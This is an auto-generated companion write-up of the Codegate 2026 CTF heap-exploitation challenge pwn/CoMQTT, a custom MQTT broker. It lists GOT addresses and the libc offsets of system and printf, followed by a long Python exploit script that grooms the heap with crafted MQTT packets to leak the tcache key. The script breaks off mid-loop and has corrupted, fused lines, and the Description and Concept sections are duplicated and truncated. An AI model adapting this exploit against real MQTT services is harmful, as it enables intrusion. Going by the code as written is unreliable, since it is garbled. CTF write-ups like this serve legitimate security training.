# pwn/CoMQTT

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25714A93A7AFC18E`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: pwn/comqtt.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/comqtt.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge ships a custom MQTT broker in extracted/deploy/mqtt, a deployment Dockerfile in extracted/Dockerfile, and the xinetd service config in extracted/xinetd.d/mqtt_server. The first important discovery is that the public port 33686 is not the MQTT broker itself. The xinetd config shows: server = /home/ctf/mqtt server_args = server port = 33686 So the challenge gives you a console of the MQTT server on 33686, and a random broker port that the MQTT clients must use is printed to that console. The solve must keep the admin connection open and also connect to the printed broker port. From the binary itself, the key fixed addresses are easy to extract: nm -n extracted/deploy/mqtt | rg 'b_retained|strlen|printf|puts' b_retained = 0x449f40 readelf -r extracted/deploy/mqtt | rg 'strlen|printf' strlen@GOT = 0x409050 printf@GOT = 0x409060 readelf -h extracted/deploy/mqtt the file type is

## Concept

This challenge ships a custom MQTT broker in extracted/deploy/mqtt, a deployment Dockerfile in extracted/Dockerfile, and the xinetd service config in extracted/xinetd.d/mqtt_server. The first important discovery is that the public port 33686 is not the MQTT broker itself. The xinetd config shows: server = /home/ctf/mqtt server_args = server port = 33686 So the challenge gives you a console of the MQTT server on 33686, and a random broker port that the MQTT clients must use is printed to that console. The solve must keep the admin connection open and also connect to the printed broker port. From the binary itself, the key fixed addresses are easy to extract: nm -n extracted/deploy/mqtt | rg 'b_retained|strlen|printf|puts' b_retained = 0x449f40 readelf -r extracted/deploy/mqtt | rg 'strlen|printf' strlen@GOT = 0x409050 printf@GOT = 0x409060 readelf -h extracted/deploy/mqtt the file type is

## Objective

Reproduce the documented solution for pwn/CoMQTT and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Final Solve
- Final Solve (command 2)

## Tools

python, file

## Phases

### exploitation: Final Solve

Run it like this:

```python
import os
import re
import socket
import struct
import time

HOST = os.environ.get("HOST", "{target_ip}")
ADMIN_PORT = int(os.environ.get("ADMIN_PORT", "33686"))
ATTEMPTS = int(os.environ.get("ATTEMPTS", "20"))

STRLEN_GOT = 0x409050
PRINTF_GOT = 0x409060
PRINTF_OFF = 0x600F0
SYSTEM_OFF = 0x58740
RETAINED0_FIELDS = 0x44A040

S = 0x10
T = 0x30

LIVE_SOCKETS: list[socket.socket] = []

def enc_varint(n: int) -> bytes:
    out = bytearray()
    while True:
        b = n % 128
        n //= 128
        if n:
            b |= 0x80
        out.append(b)
        if not n:
            return bytes(out)

def read_varint(sock: socket.socket) -> int:
    mul = 1
    val = 0
    while True:
        c = sock.recv(1)
        if not c:
            raise EOFError("varint read failed")
        b = c[0]
        val += (b & 0x7F) * mul
        if not (b & 0x80):
            return val
        mul *= 128

def recv_pkt(sock: socket.socket) -> tuple[int, bytes]:
    hdr = sock.recv(1)
    if not hdr:
        raise EOFError("packet read failed")
    typ = hdr[0]
    rem = read_varint(sock)
    data = bytearray()
    while len(data)  bytes:
    cid_b = cid.encode()
    vh = b"\x00\x04MQTT\x04\x02\x00\x3c"
    pl = struct.pack(">H", len(cid_b)) + cid_b
    return b"\x10" + enc_varint(len(vh) + len(pl)) + vh + pl

def publish_pkt(topic: str, payload: bytes, retain: bool = True) -> bytes:
    topic_b = topic.encode()
    body = struct.pack(">H", len(topic_b)) + topic_b + payload
    return bytes([0x30 | (1 if retain else 0)]) + enc_varint(len(body)) + body

def subscribe_pkt(pid: int, topic: str) -> bytes:
    topic_b = topic.encode()
    body = struct.pack(">H", pid) + struct.pack(">H", len(topic_b)) + topic_b + b"\x00"
    return b"\x82" + enc_varint(len(body)) + body

def close_quietly(sock: socket.socket | None) -> None:
    if sock is None:
        return
    try:
        sock.close()
    except OSError:
        pass

def close_live_sockets() -> None:
    while LIVE_SOCKETS:
        close_quietly(LIVE_SOCKETS.pop())

def parse_publish(data: bytes) -> tuple[str, bytes]:
    tlen = struct.unpack(">H", data[:2])[0]
    topic = data[2 : 2 + tlen].decode(errors="replace")
    payload = data[2 + tlen :]
    return topic, payload

def mqtt_conn(host: str, port: int, name: str) -> socket.socket:
    s = socket.create_connection((host, port), timeout=3.0)
    s.settimeout(1.0)
    s.sendall(connect_pkt(name))
    typ, data = recv_pkt(s)
    if typ != 0x20 or data != b"\x00\x00":
        raise RuntimeError(f"bad CONNACK: {typ:#x} {data!r}")
    return s

def mqtt_pub(sock: socket.socket, topic: str, payload: bytes) -> None:
    sock.sendall(publish_pkt(topic, payload, True))
    time.sleep(0.05)

class Admin:
    def __init__(self, host: str, port: int):
        self.sock = socket.create_connection((host, port), timeout=3.0)
        self.sock.settimeout(0.2)
        self.buf = ""

    def close(self) -> None:
        close_quietly(self.sock)

    def _recv_some(self, deadline: float) -> str:
        out = []
        while time.time()  str:
        return self._recv_some(time.time() + delay)

    def read_banner(self) -> tuple[int, str]:
        data = self._recv_some(time.time() + 2.0)
        m = re.search(r"Broker port : (\d+)", self.buf)
        if not m:
            raise RuntimeError(f"failed to parse broker port from: {data!r}")
        return int(m.group(1)), self.buf

    def cmd(self, line: str, delay: float = 0.8) -> str:
        self.sock.sendall(line.encode() + b"\n")
        time.sleep(0.05)
        return self.drain(delay)

def leak_tcache_key(
    host: str, port: int, prefix: str
) -> tuple[int, tuple[socket.socket, socket.socket, socket.socket], tuple[str, str, str]]:
    a = mqtt_conn(host, port, prefix + "A")
    b = mqtt_conn(host, port, prefix + "B")
    c = mqtt_conn(host, port, prefix + "C")

    ta = prefix + "a"
    tb = prefix + "b"
    tc = prefix + "c"
    td = prefix + "d"
    te = prefix + "e"

    try:
        for topic, payload in (
            (ta, b"A" * S),
            (tb, b"B" * S),
            (tc, b"C" * S),
        ):
            mqtt_pub(a, topic, payload)
        mqtt_pub(a, tb, b"")
        mqtt_pub(a, td, b"D" * S)
        mqtt_pub(a, ta, b"")
        mqtt_pub(a, te, b"E" * S)

        mqtt_pub(b, tc, b"X" * T)
        b.sendall(subscribe_pkt(1, td))

        deadline = time.time() + 2.0
        while time.time() < deadline:
```

### exploitation: Final Solve (command 2)

Run it like this:

```bash
python3 solve.py
```

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `pwn/comqtt.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/comqtt.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
